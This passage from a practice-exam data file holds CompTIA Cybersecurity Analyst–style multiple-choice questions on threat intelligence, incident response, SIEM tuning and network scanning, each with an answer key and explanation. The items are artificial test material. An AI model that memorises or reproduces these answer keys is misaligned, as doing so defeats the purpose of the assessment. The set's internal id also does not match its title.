        "B": "Mean time to respond",
        "C": "Mean time to detect",
        "D": "Mean time to resolve"
      },
      "answer": [
        "C"
      ],
      "type": "single_choice"
    },
    {
      "id": 67,
      "question": "Which of the following can a software provider use to implement secure authentication and authorization mechanisms that leverage existing controls in-place on their customers' environments?",
      "options": {
        "A": "SSO",
        "B": "SASE",
        "C": "PAM",
        "D": "CASB"
      },
      "answer": [
        "A"
      ],
      "type": "single_choice"
    },
    {
      "id": 68,
      "question": "An incident response team identifies a malicious -uniform resource locator (URL) associated with a required business process and performs the following activities:\nAccess to the URL has been restricted only to the necessary users through firewall rules and Cloud Security Group rules.\nAdditional monitoring has been enabled for traffic related to that site and the allowed users.\nAll application servers that need to access that site have been patched with the latest security and software updates.\nApplication owners have been notified of the severity and need to remediate this reported issue.\nWhich of the following best describes the overall mitigation the security team is performing?",
      "options": {
        "A": "Patching solutions",
        "B": "Configuration management",
        "C": "Compensating controls",
        "D": "Attack surface management"
      },
      "answer": [
        "C"
      ],
      "type": "single_choice"
    },
    {
      "id": 69,
      "question": "There is an alert coming from the security information and event management system.\nWhich of the following is the first task an analyst should complete?",
      "options": {
        "A": "Contact the incident coordinator to communicate the vulnerability.",
        "B": "Conduct remediation activities within the recovery phase.",
        "C": "Escalate the issue to the help desk team.",
        "D": "Perform triage activities that will identify the risk."
      },
      "answer": [
        "D"
      ],
      "type": "single_choice"
    },
    {
      "id": 70,
      "question": "Which of the following occurs during the analysis phase of the incident response process?",
      "options": {
        "A": "Triage",
        "B": "Alert writing",
        "C": "Reimaging",
        "D": "Isolation"
      },
      "answer": [
        "A"
      ],
      "type": "single_choice"
    },
    {
      "id": 71,
      "question": "Which of the following phases of the incident response process will permanently remove an attacker's access to corporate resources?",
      "options": {
        "A": "Eradication",
        "B": "Containment",
        "C": "Denial of service",
        "D": "Detection"
      },
      "answer": [
        "A"
      ],
      "type": "single_choice"
    },
    {
      "id": 72,
      "question": "An analyst prepares an after action report following an incident in which multiple systems were compromised over several days. The analyst provides raw event logs from each compromised system in the report and determines that a patient-zero system cannot be found.\nWhich of the following should the analyst do to determine the patient-zero system?",
      "options": {
        "A": "Establish an accurate timeline of events.",
        "B": "Enable monitoring on the compromised systems.",
        "C": "Isolate the compromised systems before remediation.",
        "D": "Improve the content for incident updates during shift handoff.",
        "E": "Perform a reverse composition analysis on malware packages."
      },
      "answer": [
        "A"
      ],
      "type": "single_choice"
    },
    {
      "id": 73,
      "question": "An application server was recently upgraded to prefer TLS 1.3, and now users are unable to connect their clients to the server. Attempts to reproduce the error are confirmed, and clients are reporting the following: ERR_SSL_VERSION_OR_CIPHER_MISMATCH\nWhich of the following is MOST likely the root cause?",
      "options": {
        "A": "The client application is testing PFS.",
        "B": "The client application is configured to use ECDHE.",
        "C": "The client application is configured to use RC4.",
        "D": "The client application is configured to use AES-256 in GCM."
      },
      "answer": [
        "C"
      ],
      "type": "single_choice"
    }
  ]
},

  
  {
    id: "sy0-701-threats",
    code: "CSO-004",
    level: "Associate",
    title: "CompTIA Cybersecurity Analyst CSO-004 Practice Exam",
    description:
      "Focus on malware analysis, social engineering attacks, cloud threats, and security monitoring practices.",
    access: "Pro",
    items: 80,
    timeCap: 165,
    targetPass: 750,
    maxScore: 900,
    domains: [
      "Threat Intelligence",
      "Attack Vectors",
      "Monitoring",
      "Incident Response",
    ],
    "questions": [
  
{"id":1,"question":"A threat intelligence team must decide which intelligence to prioritize for detection engineering. The adversary is known to rotate infrastructure and recompile tooling every few days, but its intrusion workflow has stayed the same for years. Which investment will keep delivering defensive value the longest?","options":{"A":"Hourly-refreshed blocklists of file hashes and IP addresses attributed to the actor","B":"Behavioral detections mapped to the adversary's observed techniques and procedures","C":"A reputation feed of domains registered by the actor in the last 30 days","D":"YARA rules written against the current build of the actor's primary malware family"},"answer":["B"],"type":"single_choice","explanation":"TTPs describe behavior, which is the costliest thing for an adversary to change. Hashes, IPs, domains and tool builds are cheap to rotate."},
{"id":2,"question":"An organization is deciding where to apply its strictest network segmentation, allowing only two named upstream services to reach the target. Which asset most strongly justifies this treatment?","options":{"A":"A mission-critical ERP database server running an end-of-life operating system that cannot be patched","B":"A public web server that receives automated monthly patches","C":"A developer sandbox that is rebuilt nightly from images","D":"A public DNS resolver cluster behind a load balancer"},"answer":["A"],"type":"single_choice","explanation":"Unpatchable, business-critical legacy systems carry high impact and unremediated exposure. Segmentation limits reachability as a compensating control."},
{"id":3,"question":"An analyst receives an unstructured text document from a partner containing APT indicators. Many are defanged (for example 192[.]168[.]10[.]5 and hxxp://). The analyst needs the IPv4 addresses extracted and refanged quickly, offline, without ingesting the document into a platform. Which tool is best?","options":{"A":"Wireshark display filters","B":"Zeek with the Intelligence Framework","C":"OpenCTI with a STIX import connector","D":"CyberChef"},"answer":["D"],"type":"single_choice","explanation":"CyberChef chains operations (Fang URL/IP, Extract IP addresses) on arbitrary text locally. Wireshark and Zeek work on packets. OpenCTI wants structured data and is a platform, not a quick extractor."},
{"id":4,"question":"A utility applies network allow-listing, a unidirectional gateway, and passive monitoring to its PLC network instead of running its standard endpoint agent, active vulnerability scanner, and monthly patch cycle. Which statement best explains this approach?","options":{"A":"OT protocols cannot be encrypted, so every OT device needs a firewall","B":"OT networks have more available bandwidth, which allows heavier monitoring","C":"OT maintenance windows are unpredictable, so patches are skipped entirely","D":"Standard IT controls can disrupt deterministic real-time systems or void vendor support, so alternative controls are needed"},"answer":["D"],"type":"single_choice","explanation":"Compensating controls are used when conventional controls (agents, active scans, frequent patching) are incompatible with availability and safety requirements."},
{"id":5,"question":"A public report lists IoCs for actors exploiting an unpatched zero-day in the organization's internet-facing VPN appliance. The vendor has no fix. Which approach best reduces risk until a patch is released?","options":{"A":"Sinkholing the actor's C2 domains at the internal resolver and considering the matter handled","B":"Eradication techniques on all VPN appliances","C":"Continuous monitoring that combines the IoCs with behavioral detections for exploitation of the appliance","D":"Evidence acquisition from every VPN appliance"},"answer":["C"],"type":"single_choice","explanation":"With no patch and no confirmed compromise, the right move is heightened detection. Sinkholing covers only one stage of the attack. Eradication and evidence acquisition apply after compromise."},
{"id":6,"question":"A CISO mandates that every access request to production be authenticated and authorized using identity, device posture, and context, regardless of whether the request originates from inside the corporate network. Which concept does this describe?","options":{"A":"Zero Trust architecture","B":"Secure access service edge","C":"Next-generation firewall with application identification","D":"Privileged access management"},"answer":["A"],"type":"single_choice","explanation":"Zero Trust means no implicit trust from network location and per-request verification. SASE is a delivery model, NGFW is a control, and PAM governs privileged accounts."},
{"id":7,"question":"A company wants employees to use generative AI tools broadly while preventing leakage of regulated data and keeping use aligned to business goals. Which mechanism provides the foundational governance that enables this?","options":{"A":"Prompt engineering guidelines","B":"A non-disclosure agreement with the AI vendor","C":"An AI usage policy defining approved tools, permitted data classes, and review requirements","D":"An update to the incident response policy"},"answer":["C"],"type":"single_choice","explanation":"Usage policy sets the rules of engagement. Prompt guidance improves output quality, an NDA covers only one vendor relationship, and the IR policy is reactive."},
{"id":8,"question":"An analyst runs: tshark -r file.pcap -Y \"http or udp\". Which of the following most accurately describes the output?","options":{"A":"Only HTTPS sessions and DNS responses","B":"Cleartext HTTP packets plus every UDP datagram, including DNS, QUIC, and NTP","C":"Only cleartext HTTP requests and DNS traffic","D":"All TCP and UDP traffic regardless of application"},"answer":["B"],"type":"single_choice","explanation":"The filter is a display filter. 'http' matches dissected cleartext HTTP, and 'udp' matches all UDP, not just DNS. TLS-encrypted HTTPS over TCP is excluded."},
{"id":9,"question":"An enterprise with remote users, branch offices, and SaaS applications wants a model where security and network services are delivered from the cloud edge based on identity, with no reliance on a corporate perimeter or backhauling traffic. Which architecture fits best?","options":{"A":"Hybrid cloud with site-to-site VPNs","B":"A content delivery network","C":"Hub-and-spoke VPC peering","D":"Secure access service edge"},"answer":["D"],"type":"single_choice","explanation":"SASE converges SD-WAN with cloud-delivered security (SWG, CASB, ZTNA, FWaaS) around identity."},
{"id":10,"question":"A new SOC manager finds that analysts spend most of their time on low-fidelity alerts, mean time to acknowledge is rising, and the alert backlog grows daily. Hiring is frozen. Which action should the manager take first?","options":{"A":"Automate escalation of every alert to tier 2","B":"Subscribe to a larger threat intelligence feed","C":"Hire a customer service liaison","D":"Improve triage with severity criteria, prioritization, and playbooks"},"answer":["D"],"type":"single_choice","explanation":"Triage fixes the bottleneck. Auto-escalating everything would push noise upward, and more intel adds alerts."},
{"id":11,"question":"A SIEM rule fires dozens of high-severity alerts daily for port-scan behavior, and all of them trace to the organization's authorized vulnerability scanner. Which activity best addresses the problem?","options":{"A":"Alert tuning","B":"Data enrichment","C":"Threat hunting","D":"Dashboard creation"},"answer":["A"],"type":"single_choice","explanation":"Tuning (exclusions, thresholds, context conditions) reduces false positives. Enrichment adds context but still leaves the alert firing."},
{"id":12,"question":"A CISO sees a surge in custom scanning and enumeration against company assets and wants detailed attacker techniques and tooling, specific to activity targeting this company, without putting production at risk. Which solution is best?","options":{"A":"Canary tokens on production systems","B":"A honeypot in an isolated environment that mimics company services","C":"Subscription to industry threat reports","D":"A WAF logging attacks in front of all applications"},"answer":["B"],"type":"single_choice","explanation":"A honeypot captures full interaction detail. Canary tokens trigger only after access to something, industry reports are generic, and WAF logs cover only web-layer traffic."},
{"id":13,"question":"An analyst asks an AI assistant to correlate events from a log export. The summary cites hostnames and timestamps that appear in no source log, and rerunning the prompt yields different fabricated details. No malicious input was supplied and the model was not recently retrained. Which best describes this?","options":{"A":"Model poisoning","B":"Hallucination","C":"Prompt injection","D":"Training data exposure"},"answer":["B"],"type":"single_choice","explanation":"Plausible but fabricated, inconsistent output without adversarial input or tampering is a hallucination. Analysts must verify AI output against source data."},
{"id":14,"question":"According to the Pyramid of Pain, which indicator type causes the adversary the most pain and effort to change?","options":{"A":"Network and host artifacts","B":"Tools","C":"TTPs","D":"Domain names"},"answer":["C"],"type":"single_choice","explanation":"Hash values, IPs, domains, artifacts, tools, and TTPs rise in difficulty to change. TTPs are at the top."},
{"id":15,"question":"A new analyst on a security improvement project wants to understand the engineers' workflows and skill sets and sets up a recurring weekly call. Which purpose does this call best serve?","options":{"A":"Delivering formal incident response training","B":"Hosting vendor product demonstrations","C":"Responding to customer requirements","D":"Managing and facilitating team coordination"},"answer":["D"],"type":"single_choice","explanation":"A recurring sync aligns workflow, roles, and capabilities, which is team coordination."},
{"id":16,"question":"A full-packet capture of two days of traffic from file server 10.213.4.27 is in suspicious.pcap. The team suspects DNS tunneling exfiltration. Which command best extracts the potentially leaked data?","options":{"A":"strings suspicious.pcap | grep 10.213.4.27","B":"zeek -r suspicious.pcap ; grep 10.213.4.27 files.log","C":"snort -r suspicious.pcap ; grep eve.log 10.213.4.27","D":"tshark -r suspicious.pcap -Y \"dns && ip.src==10.213.4.27\" -T fields -e dns.qry.name"},"answer":["D"],"type":"single_choice","explanation":"Tunneled data is encoded in query names. The tshark command extracts exactly those fields for the suspect host. Zeek's files.log tracks file transfers and the other options do not isolate DNS content."},
{"id":17,"question":"An analyst must configure SIEM collection to capture the deobfuscated content of fileless PowerShell attacks (Event ID 4104). Which log requires additional configuration, such as enabling Script Block Logging via Group Policy?","options":{"A":"Microsoft-Windows-WMI-Activity/Operational","B":"Microsoft-Windows-PowerShell/Operational","C":"Microsoft-Windows-TerminalServices-LocalSessionManager/Operational","D":"Microsoft-Windows-Sysmon/Operational"},"answer":["B"],"type":"single_choice","explanation":"Event 4104 lives in the PowerShell Operational log and requires script block logging to be enabled. WMI-Activity and Sysmon do not record script content."},
{"id":18,"question":"A suspicious binary sits on an air-gapped analysis machine with no internet access. The analyst wants a fast, offline way to detect known malicious code patterns in it. Which should the analyst use?","options":{"A":"VirusTotal web submission","B":"WHOIS","C":"YARA rules","D":"strings alone"},"answer":["C"],"type":"single_choice","explanation":"YARA runs locally and matches rule-defined patterns. VirusTotal needs network access and disclosure of the sample, and strings only lists text."},
{"id":19,"question":"Which statement best explains the purpose of the Pyramid of Pain in threat intelligence?","options":{"A":"It categorizes attack activity into spoofing, tampering, and repudiation","B":"It compares open-source with closed-source intelligence by cost","C":"It measures operational damage an actor can cause before detection","D":"It ranks indicator types by how much effort the adversary must spend to change them, guiding detection investment"},"answer":["D"],"type":"single_choice","explanation":"The pyramid guides defenders toward detections that impose higher cost on adversaries. STRIDE is the option about spoofing/tampering."},
{"id":20,"question":"A laptop's full-disk encryption is in place. Which scenario does encryption at rest most directly protect against?","options":{"A":"Malware running in the logged-in user's session reading files","B":"Offline access to the drive's data after the laptop is lost or stolen","C":"An insider emailing files to a personal account","D":"Tampering with files on the corporate network share"},"answer":["B"],"type":"single_choice","explanation":"Data is decrypted while the user is logged in, so session-based threats are not stopped. Encryption at rest addresses offline physical access."},
{"id":21,"question":"A SOC's incident investigations are hampered because events from firewalls, servers, and cloud services show timestamps that differ by minutes, which breaks event correlation. Which control is the best fix?","options":{"A":"Account federation","B":"Secure access service edge","C":"Application programming interfaces","D":"Network Time Protocol synchronization"},"answer":["D"],"type":"single_choice","explanation":"Accurate correlation requires consistent time, which NTP provides across sources."},
{"id":22,"question":"An analyst requests a paid subscription to a vendor-curated feed derived from the vendor's proprietary telemetry and restricted to paying customers. How is this intelligence best classified?","options":{"A":"Threat modeling","B":"Closed-source intelligence","C":"Threat mapping","D":"Open-source intelligence"},"answer":["B"],"type":"single_choice","explanation":"Paid, proprietary, access-restricted intelligence is closed-source (commercial)."},
{"id":23,"question":"A new vulnerability scanner will use root, domain administrator, and local administrator credentials on every system. Which measure best reduces the risk of this concentrated access?","options":{"A":"Single sign-on for all administrators","B":"Agentless scanning of critical targets","C":"Integrating the scanner with a PAM solution for vaulted, time-limited, token-based credentials with rotation","D":"A single long, complex shared password stored in the scanner"},"answer":["C"],"type":"single_choice","explanation":"PAM limits exposure via vaulting, just-in-time checkout, and rotation. SSO does not reduce the credential's power and agentless scanning is not a credential control."},
{"id":24,"question":"A remote company fears insiders hired by the company will steal intellectual property. The security director wants to identify the tactics, techniques, and procedures (TTPs) these insiders use after being hired. Which TWO solutions best accomplish this?","options":{"A":"Subscribing to an identity proofing service","B":"Deploying EDR that records process, command-line, and file activity","C":"Conducting thorough background checks on incoming employees","D":"Using user behavior analytics detections in the SIEM","E":"Manual validation of identification documents","F":"Regex-based DLP blocking rules only"},"answer":["B","D"],"type":"multiple_choice","explanation":"TTPs are observed behaviors. EDR telemetry and UEBA both surface behavior after hire. Identity proofing and background checks are pre-hire or onboarding controls, and DLP detects content movement rather than technique."},
{"id":25,"question":"A SAST scan flags hard-coded database credentials in source code. Which recommendation fixes the root problem, supporting runtime retrieval and rotation?","options":{"A":"Obfuscate the credentials in the source","B":"Enable single sign-on for the application","C":"Integrate a secrets management solution","D":"Deploy a PAM tool for developers"},"answer":["C"],"type":"single_choice","explanation":"Secrets management removes credentials from code and provides runtime access, audit, and rotation. Obfuscation only hides them."},
{"id":26,"question":"Two organizations are exploring a security partnership to share information and resources during incidents. They are pre-contract, no specifics are defined, and they want a non-binding statement of mutual intent. Which artifact is most appropriate?","options":{"A":"SLA","B":"MOU","C":"SLO","D":"NDA"},"answer":["B"],"type":"single_choice","explanation":"An MOU documents general intent and scope at an early stage. An SLA requires defined metrics, and an NDA only covers confidentiality."},
{"id":27,"question":"A Zero Trust architecture forces MFA reauthentication every two hours. What is the primary security advantage?","options":{"A":"It improves the accuracy of device inventories","B":"It limits how long stolen credentials or session tokens remain usable","C":"It rotates encryption keys to prevent brute forcing","D":"It prevents rainbow table attacks"},"answer":["B"],"type":"single_choice","explanation":"Periodic reauthentication shrinks the window in which compromised credentials or sessions can be abused."},
{"id":28,"question":"An analyst must inventory devices on a live oil and gas pipeline network where devices communicate over IPv4 using HTTP (80) and Modbus (502). Availability and safety are paramount. Which approach is best?","options":{"A":"nmap -T2 -A -p 80,502 across the subnet","B":"Passive monitoring from a SPAN port with ICS-aware dissectors to identify devices from observed traffic","C":"An IT vulnerability scanner targeting ports 80 and 502","D":"masscan --open-only -p80,502 across the subnet"},"answer":["B"],"type":"single_choice","explanation":"Passive discovery has no impact on fragile PLCs. Active scans, even slowed or with -A scripts, can crash devices."},
{"id":29,"question":"Law enforcement subpoenas a company for all records related to activity from IP address 154.21.154.21. Logs on relevant systems roll over every 30 days. What should the analyst do first?","options":{"A":"Acquire a forensic image of the logs","B":"Issue a legal hold to preserve the relevant records","C":"Hash-verify the existing log archives","D":"Begin the chain of custody form"},"answer":["B"],"type":"single_choice","explanation":"Legal hold stops deletion and rollover so evidence is preserved before collection and handling steps."},
{"id":30,"question":"An organization outsources incident response. Why is it important for the organization to understand the service-level objectives (SLOs) in the arrangement?","options":{"A":"They reveal hidden costs in the SLA","B":"They define the organization's risk appetite in an MOU","C":"They are specific, measurable targets used to track performance against KPIs","D":"They allow an objective risk score to be calculated"},"answer":["C"],"type":"single_choice","explanation":"SLOs are measurable targets inside the SLA that let the customer evaluate provider performance."},
{"id":31,"question":"Wireless clients are frequently disconnected and automatically reconnect. The APs, controller, and clients are healthy. Which method is best for determining the source of the disconnections?","options":{"A":"Reviewing authentication logs for impossible travel","B":"Investigating IPs of failed authentications in RADIUS logs","C":"Capturing the airspace with Kismet to look for deauthentication frames and their source","D":"Using aireplay-ng to disconnect suspicious stations and capture their handshakes"},"answer":["C"],"type":"single_choice","explanation":"Repeated disconnects with healthy systems point to forged deauth frames, which are visible in a wireless capture. Option D is an attack technique."},
{"id":32,"question":"After moving email fully on premises, the SPF record was legitimately set to: v=spf1 ip4:200.100.50.25/32 -all. A threat actor changes it to: v=spf1 include:cloud.mailprovider.com ip4:100.50.25.10 -all. Legitimate mail is now flagged as spam. Why?","options":{"A":"The -all qualifier was changed to SoftFail","B":"Adding the cloud provider caused a DNS lookup limit failure","C":"The company's sending IP 200.100.50.25 was removed, so legitimate mail now fails SPF","D":"The subnet mask was removed from the IP"},"answer":["C"],"type":"single_choice","explanation":"The legitimate server is no longer authorized, so SPF fails with a hard fail (-all) and receivers treat the mail as spam."},
{"id":33,"question":"The CIO requires users to stop using a legacy system that no longer gets security updates, and the system will be decommissioned. No compensating controls are added. Which risk strategy is this?","options":{"A":"Acceptance","B":"Transference","C":"Mitigation","D":"Avoidance"},"answer":["D"],"type":"single_choice","explanation":"Eliminating the activity that creates the risk is avoidance."},
{"id":34,"question":"During an incident, logs went to a stand-alone console nobody checked daily, so the SLA for detection was exceeded. Which change best prevents recurrence?","options":{"A":"Reevaluating the detection SLA to fit current operations","B":"Using a centralized dashboard for monitoring","C":"Shortening the log forwarding interval","D":"Automating ingestion into the stand-alone console"},"answer":["B"],"type":"single_choice","explanation":"The failure was visibility. Centralized monitoring puts alerts where analysts already work."},
{"id":35,"question":"SIEM alerts have been confirmed as true positives against an internal application. Which step is most critical for understanding business impact at this stage?","options":{"A":"Root cause analysis","B":"Notifying the legal team","C":"Identifying stakeholders and application owners","D":"Reviewing regulatory requirements"},"answer":["C"],"type":"single_choice","explanation":"Stakeholders and owners know what the application does and what loss means. Root cause comes later."},
{"id":36,"question":"Which action does an incident response analyst perform during the recovery phase?","options":{"A":"Restore systems from known-good backups and validate integrity before returning to production","B":"Isolate the affected system from the network","C":"Confirm that malicious activity occurred","D":"Write the final report"},"answer":["A"],"type":"single_choice","explanation":"Isolation is containment, confirmation is detection and analysis, and the report is post-incident."},
{"id":37,"question":"An analyst confirms a phishing link was designed to steal credentials and that the user visited it. The URL has been blocked and the password reset, no evidence of credential use is found, and the user is assigned training. The analyst closes the case with no further documentation. Which phase was neglected?","options":{"A":"Recovery","B":"Containment","C":"Analysis","D":"Post-incident activity"},"answer":["D"],"type":"single_choice","explanation":"Lessons learned, IoC sharing, detection updates, and documentation were skipped."},
{"id":38,"question":"A penetration test finds many XSS and SQL injection vulnerabilities across a web application. Which is the most likely underlying cause?","options":{"A":"Missing HSTS header","B":"Lack of secure input validation and output encoding","C":"Lack of endpoint protection","D":"A misconfigured WAF"},"answer":["B"],"type":"single_choice","explanation":"Both flaw classes stem from untrusted input being interpreted as code. A WAF is a compensating layer, not the root cause."},
{"id":39,"question":"Which statement best explains compensating controls?","options":{"A":"They fully remediate vulnerabilities too costly to fix","B":"They are deployed only after systems reach compliance","C":"They address only the threat side of the risk equation","D":"They provide alternative risk reduction when the preferred remediation cannot be applied, without removing the vulnerability"},"answer":["D"],"type":"single_choice","explanation":"Compensating controls reduce exposure but leave the underlying vulnerability in place."},
{"id":40,"question":"Which situation most likely leads an organization to implement compensating controls?","options":{"A":"A vulnerability was determined to be a false positive","B":"A mission-critical system has an exploitable vulnerability for which no vendor patch exists","C":"A vulnerability affects a product the organization does not use","D":"A fix has been tested and deployed to production"},"answer":["B"],"type":"single_choice","explanation":"When remediation is impossible and the asset is critical, compensating controls are needed."},
{"id":41,"question":"A company must design controls for broken access control, reflected XSS, CSRF, injection flaws, and directory traversal. Which resource provides the most comprehensive, directly applicable recommendations?","options":{"A":"MITRE ATT&CK","B":"OWASP Web Security Testing Guide","C":"Diamond Model of Intrusion Analysis","D":"Cyber Kill Chain"},"answer":["B"],"type":"single_choice","explanation":"These are web application vulnerabilities, and OWASP guidance covers testing and remediation for them. The others model adversary behavior."},
{"id":42,"question":"A vendor discloses a vulnerability in a locally installed library. Scheduled unauthenticated network scans report nothing. After the analyst changes the scan method by installing software on each host, the vulnerability is found. Which scan type was configured?","options":{"A":"Agent-based","B":"External","C":"Passive network","D":"Unauthenticated network"},"answer":["A"],"type":"single_choice","explanation":"Agents run locally and see installed software and configuration that network probes cannot."},
{"id":43,"question":"A SOC manager believes after action reports are completed too slowly after incidents end. Which metric best quantifies this?","options":{"A":"Mean time to remediate","B":"Mean time between failures","C":"Mean time to respond","D":"Mean time to close"},"answer":["D"],"type":"single_choice","explanation":"Mean time to close captures the full incident lifecycle including documentation and reporting."},
{"id":44,"question":"A phishing simulation reports a 22% click rate. What does the click rate by itself most directly measure?","options":{"A":"Email filter effectiveness","B":"Employee susceptibility, reflecting security awareness","C":"The speed of responding to social engineering","D":"False-positive rate of DLP"},"answer":["B"],"type":"single_choice","explanation":"Click rate shows how many users interacted. Response speed would be measured by report time."},
{"id":45,"question":"An administrator at a partner organization is unsure whether an assigned collaboration task is authorized. Which document best defines the agreed scope of cooperative activities between the partners?","options":{"A":"Service-level agreement","B":"Executive summary","C":"Compliance report","D":"Memorandum of understanding"},"answer":["D"],"type":"single_choice","explanation":"An MOU records what the parties agreed to do together."},
{"id":46,"question":"A SOC manager substantially updates the incident response plan and wants all stakeholders, including legal, communications, and IT, to walk through and validate it collaboratively without affecting production. What is best?","options":{"A":"Red-team event","B":"Penetration test","C":"Tabletop exercise","D":"Security awareness training"},"answer":["C"],"type":"single_choice","explanation":"Tabletop exercises are discussion-based and let stakeholders test roles and plan content safely."},
{"id":47,"question":"An analyst must check an ICS host (192.168.1.5) for insecure services such as FTP, Telnet, and HTTP while minimizing impact on uptime. Which command is best?","options":{"A":"nmap -sT -T2 --max-rate 10 -p 21,23,80 192.168.1.5","B":"nmap -sS -T5 -p- -A 192.168.1.5","C":"nmap -sU -T4 --script vuln 192.168.1.5","D":"nmap -O -sV --version-all -T4 192.168.1.5"},"answer":["A"],"type":"single_choice","explanation":"A slow, rate-limited TCP connect scan on specific ports is the least disruptive. The others are aggressive or run intrusive scripts."},
{"id":48,"question":"A developer wants to observe how code behaves in a fully compiled, running application during quality assurance. Which testing type is this?","options":{"A":"Static analysis","B":"Software composition analysis","C":"Manual code review","D":"Dynamic analysis"},"answer":["D"],"type":"single_choice","explanation":"Dynamic testing examines behavior at runtime. Static and code review examine code without executing it."},
{"id":49,"question":"What is the main concept behind using an attack methodology framework?","options":{"A":"Prioritizing vulnerabilities by likelihood and consequence","B":"Assuming networks are hostile and verifying every request","C":"Approaching defense from the adversary's perspective, using common behaviors and motivations to identify secure solutions","D":"Continuous monitoring with rapid fixes instead of patch cycles"},"answer":["C"],"type":"single_choice","explanation":"Frameworks like ATT&CK and the Kill Chain model adversary behavior to inform defense."},
{"id":50,"question":"An analyst must identify the services and their versions running on every port of the public-facing Windows and Linux hosts listed in hosts.txt. Which command is best?","options":{"A":"nmap -sV -p- -iL hosts.txt","B":"nmap -O -p- -iL hosts.txt","C":"nmap -sn -iL hosts.txt","D":"nmap -sS -O --top-ports 10 -iL hosts.txt"},"answer":["A"],"type":"single_choice","explanation":"-sV detects services and versions and -p- covers all 65535 ports. -O only fingerprints OS, -sn only discovers hosts, and top-ports misses services."},
{"id":51,"question":"An analyst must visualize threat intelligence relating adversaries, their infrastructure (IPs, domains), capabilities (tools), and victims. Which framework best structures this?","options":{"A":"Diamond Model of Intrusion Analysis","B":"Exploit Prediction Scoring System","C":"Cyber Kill Chain","D":"MITRE ATT&CK with D3FEND"},"answer":["A"],"type":"single_choice","explanation":"The Diamond Model links adversary, infrastructure, capability, and victim. EPSS scores exploit likelihood and the Kill Chain is a linear stage model."},
{"id":52,"question":"A SOC manager reviews a contract signed by the CFO, the sales director, and a customer, which contains KPIs, to determine whether a breach occurred. Which document is this?","options":{"A":"Memorandum of understanding","B":"Return on investment report","C":"Risk management plan","D":"Service-level agreement"},"answer":["D"],"type":"single_choice","explanation":"An SLA is the binding contract that defines measurable performance targets and consequences."},
{"id":53,"question":"Which is the best strategy for prioritizing vulnerabilities for remediation?","options":{"A":"Remediate in the order they appear in the report","B":"Remediate by CVSS base score only","C":"Remediate using risk-based criteria (severity, exploitability, asset criticality) within organizationally defined timeframes","D":"Remediate in alphabetical order of description"},"answer":["C"],"type":"single_choice","explanation":"Context-aware prioritization under policy timelines beats raw scores or report order."},
{"id":54,"question":"A credentialed scan finds many critical vulnerabilities that cannot be immediately fixed. Which set of reasons is most likely?","options":{"A":"Lack of technical skills, no test environment, no asset inventory","B":"Physical access issues, no vendor support, missing documentation","C":"Inaccurate asset inventory, missing documentation, no authorization","D":"Legacy and proprietary systems, no patch availability, vendor dependencies"},"answer":["D"],"type":"single_choice","explanation":"Constraints that block remediation across many assets are typically legacy/proprietary platforms and vendor limits."},
{"id":55,"question":"Which best describes the main benefit of the MITRE ATT&CK Navigator?","options":{"A":"Blocking adversary activity automatically","B":"Reverse engineering malware","C":"Building security defense tools","D":"Visualizing adversary technique coverage in layers to identify gaps in defenses"},"answer":["D"],"type":"single_choice","explanation":"Navigator annotates the ATT&CK matrix to compare detections or actor techniques and reveal gaps."},
{"id":56,"question":"Which term describes the risk that remains after controls and mitigations have been implemented?","options":{"A":"Inherent","B":"Residual","C":"Target","D":"Appetite"},"answer":["B"],"type":"single_choice","explanation":"Inherent risk is before controls, residual is after, and appetite is the amount the organization is willing to accept."},
{"id":57,"question":"Which best describes why root cause analysis is an important part of incident response?","options":{"A":"It lets responders isolate systems during an active incident","B":"It guarantees stakeholders that no customer data was disclosed","C":"It identifies systemic issues so leadership can allocate resources to fix problems across groups","D":"It is always legally mandated after an incident"},"answer":["C"],"type":"single_choice","explanation":"RCA drives long-term improvement. Isolation is containment, and RCA cannot guarantee no disclosure."},
{"id":58,"question":"Which technique would an analyst use when assessing a web server for vulnerabilities using the OWASP testing framework?","options":{"A":"Directory traversal testing","B":"Watering hole","C":"Evil twin","D":"Honeypot deployment"},"answer":["A"],"type":"single_choice","explanation":"Path traversal testing is part of the OWASP guide. The others are attack or deception techniques."},
{"id":59,"question":"A SOC analyst notices a source sending SYN packets to every port 1-65535 on all hosts in a subnet, with no payloads delivered. Which Cyber Kill Chain stage is most likely occurring?","options":{"A":"Delivery","B":"Weaponization","C":"Installation","D":"Reconnaissance"},"answer":["D"],"type":"single_choice","explanation":"Port sweeping without exploitation maps services, which is reconnaissance."},
{"id":60,"question":"A scan of servers misidentifies several OS versions. Which option best improves accuracy?","options":{"A":"Update scan plug-ins","B":"Upgrade the server OS","C":"Use passive fingerprinting","D":"Perform credentialed scans"},"answer":["D"],"type":"single_choice","explanation":"Credentialed scans read the OS and patch level directly instead of inferring it from network responses."},
{"id":61,"question":"After a ransomware attack, an analyst reruns infrastructure as code to build a new environment from validated images and restores data from clean backups before returning to production. Which phase is this?","options":{"A":"Containment","B":"Detection","C":"Recovery","D":"Post-incident activity"},"answer":["C"],"type":"single_choice","explanation":"Rebuilding and restoring clean systems to service is recovery."},
{"id":62,"question":"Why should Zero Trust be followed in cloud-based architectures?","options":{"A":"It increases encryption entropy","B":"It enforces separation of duties","C":"It provides active monitoring for threat detection","D":"It reduces the attack surface and limits lateral movement through least-privilege, per-request verification"},"answer":["D"],"type":"single_choice","explanation":"Zero Trust limits implicit access and blast radius."},
{"id":63,"question":"SIEM alerts show a potentially unwanted program installed on multiple devices. Which action best determines whether an incident is occurring?","options":{"A":"Reimage the devices immediately","B":"Run manual scans on all devices and quarantine findings","C":"Use packet captures to analyze traffic for communication with C2 destinations","D":"Isolate the devices on a VLAN with no external access"},"answer":["C"],"type":"single_choice","explanation":"Network behavior reveals malicious activity. Reimaging or isolating first could destroy evidence or prevent determination."},
{"id":64,"question":"Which tool provides logs showing user access to prohibited cloud storage and whether a file was downloaded to a personal device?","options":{"A":"CASB","B":"SDN","C":"EDR","D":"SASE alone"},"answer":["A"],"type":"single_choice","explanation":"A CASB sits between users and cloud services and logs sessions, uploads, and downloads."},
{"id":65,"question":"Which is the most comprehensive type of report associated with a closed incident?","options":{"A":"After action report","B":"Situation report","C":"Root cause analysis","D":"Lessons-learned summary"},"answer":["A"],"type":"single_choice","explanation":"After action reports cover timeline, actions, impact, and findings. RCA and lessons learned are subsets."},
{"id":66,"question":"Vulnerabilities are being identified weeks after their public disclosure. Which KPI most likely needs adjustment?","options":{"A":"Mean time to acknowledge","B":"Mean time to respond","C":"Mean time to resolve","D":"Mean time to detect"},"answer":["D"],"type":"single_choice","explanation":"The delay is in identification, which is detection."},
